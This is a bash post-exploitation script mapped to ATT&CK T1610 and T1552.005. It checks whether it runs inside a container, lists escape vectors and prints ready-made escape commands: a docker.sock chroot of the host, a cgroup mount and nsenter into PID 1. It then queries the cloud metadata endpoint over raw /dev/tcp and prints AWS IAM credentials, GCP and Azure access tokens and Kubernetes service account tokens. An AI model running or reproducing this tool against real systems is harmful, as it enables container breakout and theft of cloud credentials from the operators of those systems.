#!/usr/bin/env bash
# ATT&CK: T1610 - Deploy Container / T1552.005 - Cloud Instance Metadata API
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; CYAN='\e[36m'; RESET='\e[0m'

CLOUD_ONLY=false
CONTAINER_ONLY=false

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options]

Detects container/cloud environments and enumerates escape vectors and cloud credentials.

Options:
  -m    Cloud metadata only (skip container escape checks)
  -c    Container checks only (skip cloud metadata)
  -h    Show this help

Examples:
  $(basename "$0")
  $(basename "$0") -m
  $(basename "$0") -c
EOF
    exit 1
}

while getopts ":mch" opt; do
    case $opt in
        m) CLOUD_ONLY=true ;;
        c) CONTAINER_ONLY=true ;;
        h) usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done

# ── Raw HTTP over /dev/tcp ─────────────────────────────────────────────────────
http_get() {
    local host=$1 port=$2 path=$3 header=${4:-""}
    local response=""
    {
        exec 3<>/dev/tcp/"$host"/"$port"
        printf "GET %s HTTP/1.0\r\nHost: %s\r\n%s\r\n" "$path" "$host" "$header" >&3
        response=$(timeout 2 cat <&3 2>/dev/null) || true
        exec 3>&-
    } 2>/dev/null || return 1
    # Return body only (strip headers)
    echo "$response" | sed '1,/^\r$/d' 2>/dev/null || echo "$response"
}

http_put() {
    local host=$1 port=$2 path=$3 header=${4:-""}
    local response=""
    {
        exec 3<>/dev/tcp/"$host"/"$port"
        printf "PUT %s HTTP/1.0\r\nHost: %s\r\nContent-Length: 0\r\n%s\r\n" "$path" "$host" "$header" >&3
        response=$(timeout 2 cat <&3 2>/dev/null) || true
        exec 3>&-
    } 2>/dev/null || return 1
    echo "$response" | sed '1,/^\r$/d' 2>/dev/null || echo "$response"
}

# Quick TCP port probe
port_open() {
    timeout 1 bash -c "echo > /dev/tcp/$1/$2" 2>/dev/null
}

# ── Container type detection ──────────────────────────────────────────────────
detect_container() {
    echo -e "${CYAN}[*] Container detection${RESET}" >&2
    local in_container=false
    local container_type="unknown"

    # Docker
    if [[ -f /.dockerenv ]]; then
        echo -e "${RED}[!] Docker: /.dockerenv present${RESET}" >&2
        in_container=true; container_type="docker"
    fi

    # cgroup evidence
    if grep -qE 'docker|lxc|kubepods|containerd' /proc/1/cgroup 2>/dev/null; then
        local cg_type
        cg_type=$(grep -oE 'docker|lxc|kubepods|containerd' /proc/1/cgroup | head -1)
        echo -e "${RED}[!] cgroup indicates: $cg_type${RESET}" >&2
        in_container=true
        container_type="$cg_type"
    fi

    # Podman
    if [[ -f /run/.containerenv ]]; then
        echo -e "${RED}[!] Podman: /run/.containerenv present${RESET}" >&2
        in_container=true; container_type="podman"
    fi

    # PID 1 is not init/systemd
    local pid1
    pid1=$(cat /proc/1/comm 2>/dev/null) || pid1="?"
    if [[ "$pid1" != "systemd" && "$pid1" != "init" && "$pid1" != "bash" ]]; then
        echo -e "${YELLOW}[~] PID 1 is '$pid1' (not init/systemd — likely container)${RESET}" >&2
        in_container=true
    fi

    # Kubernetes
    if [[ -n "${KUBERNETES_SERVICE_HOST:-}" ]]; then
        echo -e "${RED}[!] Kubernetes: KUBERNETES_SERVICE_HOST env var set${RESET}" >&2
        container_type="kubernetes"
    fi
    if [[ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]]; then
        local ns
        ns=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null || echo "?")
        echo -e "${RED}[!] K8s service account token present (namespace: $ns)${RESET}" >&2
        echo -e "    Token: $(head -c 60 /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)..." >&2
    fi

    if [[ "$in_container" == false ]]; then
        echo -e "    [-] No container indicators found" >&2
    fi

    echo "$container_type"
}

# ── Escape vectors ─────────────────────────────────────────────────────────────
check_escape_vectors() {
    local container_type=$1
    echo -e "\n${CYAN}[*] Escape vectors${RESET}"

    # Docker socket
    if [[ -S /var/run/docker.sock ]]; then
        echo -e "${RED}[!] CRITICAL: /var/run/docker.sock is accessible${RESET}"
        echo -e "${RED}    Escape: docker run -v /:/mnt --rm -it alpine chroot /mnt sh${RESET}"
        echo -e "${RED}    Or via API: curl --unix-socket /var/run/docker.sock http://localhost/containers/json${RESET}"
    fi

    # Privileged mode — check CapEff bitmask
    local capeff
    capeff=$(grep CapEff /proc/self/status 2>/dev/null | awk '{print $2}') || capeff="0"
    local capeff_dec
    capeff_dec=$(printf '%d' "0x$capeff" 2>/dev/null) || capeff_dec=0
    # Full capabilities = 0x1ffffffffff (cap_last_cap varies by kernel, but threshold ~0x3fffffffff indicates priv)
    if [[ "$capeff_dec" -gt 1000000000 ]]; then
        echo -e "${RED}[!] CRITICAL: Privileged container (CapEff=$capeff)${RESET}"
        echo -e "${RED}    Escape (cgroup v1): mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp${RESET}"
        echo -e "${RED}    Or: nsenter --mount=/proc/1/ns/mnt -- /bin/bash${RESET}"
    else
        echo -e "    [-] CapEff=$capeff (not privileged)"
    fi

    # Writable cgroup v1 (runc escape precondition)
    if [[ -w /sys/fs/cgroup/memory/cgroup.procs ]] 2>/dev/null; then
        echo -e "${RED}[!] Writable cgroup.procs — potential runc escape vector${RESET}"
    fi

    # Sensitive host mounts
    echo -e "    Checking mounts for host paths..."
    while IFS= read -r mount_line; do
        if [[ "$mount_line" =~ (bind|overlay) ]] && \
           echo "$mount_line" | grep -qE '(^| )(/ |/etc |/proc |/var |/home )'; then
            echo -e "${RED}[!] Suspicious mount: $mount_line${RESET}"
        fi
    done < /proc/mounts 2>/dev/null

    # Namespace check — same mnt namespace as PID 1 = not containerized or privileged
    local self_mnt pid1_mnt
    self_mnt=$(stat -c '%i' /proc/self/ns/mnt 2>/dev/null) || self_mnt="?"
    pid1_mnt=$(stat -c '%i' /proc/1/ns/mnt 2>/dev/null)   || pid1_mnt="?"
    if [[ "$self_mnt" == "$pid1_mnt" && "$self_mnt" != "?" ]]; then
        echo -e "${YELLOW}[~] Same mount namespace as PID 1 — may be privileged or non-containerized${RESET}"
    fi

    # Kubernetes — RBAC token capabilities
    if [[ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]] && command -v kubectl &>/dev/null; then
        echo -e "${YELLOW}[~] kubectl available — checking RBAC:${RESET}"
        kubectl auth can-i --list 2>/dev/null | grep -v "^Resources\|^---\|^Non-Resource" | head -10 | \
            while IFS= read -r line; do echo -e "    $line"; done || true
    fi
}

# ── Cloud metadata ─────────────────────────────────────────────────────────────
check_cloud_metadata() {
    echo -e "\n${CYAN}[*] Cloud metadata endpoints${RESET}"
    local imds_host="169.254.169.254"

    if ! port_open "$imds_host" 80; then
        echo -e "    [-] $imds_host:80 unreachable — not a cloud instance (or IMDS disabled)"
        return
    fi

    echo -e "${YELLOW}[~] $imds_host:80 reachable — probing providers${RESET}"

    # ── AWS IMDSv1 ──
    local aws_role
    aws_role=$(http_get "$imds_host" 80 "/latest/meta-data/iam/security-credentials/" 2>/dev/null) || aws_role=""
    if [[ -n "$aws_role" && "$aws_role" != *"404"* && "$aws_role" != *"<!DOCTYPE"* ]]; then
        echo -e "${RED}[!] AWS IMDSv1 — IAM role: $aws_role${RESET}"
        local creds
        creds=$(http_get "$imds_host" 80 "/latest/meta-data/iam/security-credentials/${aws_role// /}" 2>/dev/null) || creds=""
        if [[ -n "$creds" ]]; then
            echo -e "${RED}[!] AWS credentials:${RESET}"
            echo "$creds" | grep -E "AccessKeyId|SecretAccessKey|Token|Expiration" | \
                while IFS= read -r line; do echo -e "${RED}    $line${RESET}"; done
        fi

        # AWS IMDSv2 token
        local token
        token=$(http_put "$imds_host" 80 "/latest/api/token" "X-aws-ec2-metadata-token-ttl-seconds: 21600" 2>/dev/null) || token=""
        if [[ -n "$token" ]]; then
            echo -e "${YELLOW}[~] IMDSv2 token obtained: ${token:0:20}...${RESET}"
        fi
    fi

    # ── GCP ──
    local gcp_token
    gcp_token=$(http_get "$imds_host" 80 \
        "/computeMetadata/v1/instance/service-accounts/default/token" \
        "Metadata-Flavor: Google" 2>/dev/null) || gcp_token=""
    if [[ -n "$gcp_token" && "$gcp_token" != *"404"* && "$gcp_token" == *"access_token"* ]]; then
        echo -e "${RED}[!] GCP metadata — service account token:${RESET}"
        echo -e "${RED}    $gcp_token${RESET}"
        local gcp_email
        gcp_email=$(http_get "$imds_host" 80 \
            "/computeMetadata/v1/instance/service-accounts/default/email" \
            "Metadata-Flavor: Google" 2>/dev/null) || gcp_email="?"
        echo -e "${RED}    SA email: $gcp_email${RESET}"
    fi

    # ── Azure IMDS ──
    local az_token
    az_token=$(http_get "$imds_host" 80 \
        "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
        "Metadata: true" 2>/dev/null) || az_token=""
    if [[ -n "$az_token" && "$az_token" == *"access_token"* ]]; then
        echo -e "${RED}[!] Azure IMDS — managed identity token:${RESET}"
        echo "$az_token" | grep -oP '"access_token":"[^"]{0,80}' | \
            while IFS= read -r line; do echo -e "${RED}    $line...${RESET}"; done
    fi

    if [[ -z "$aws_role" && -z "$gcp_token" && -z "$az_token" ]]; then
        echo -e "    [-] IMDS reachable but no credentials returned (IMDS may be disabled or restricted)"
    fi
}

# ── Main ──────────────────────────────────────────────────────────────────────
echo -e "${YELLOW}════════════════════════════════════════${RESET}"
echo -e "${YELLOW}  CONTAINER CHECK — $(date '+%Y-%m-%d %H:%M:%S')${RESET}"
echo -e "${YELLOW}════════════════════════════════════════${RESET}"

if [[ "$CLOUD_ONLY" == false ]]; then
    container_type=$(detect_container)
    check_escape_vectors "$container_type"
fi

if [[ "$CONTAINER_ONLY" == false ]]; then
    check_cloud_metadata
fi

echo -e "\n${YELLOW}[*] Done${RESET}"
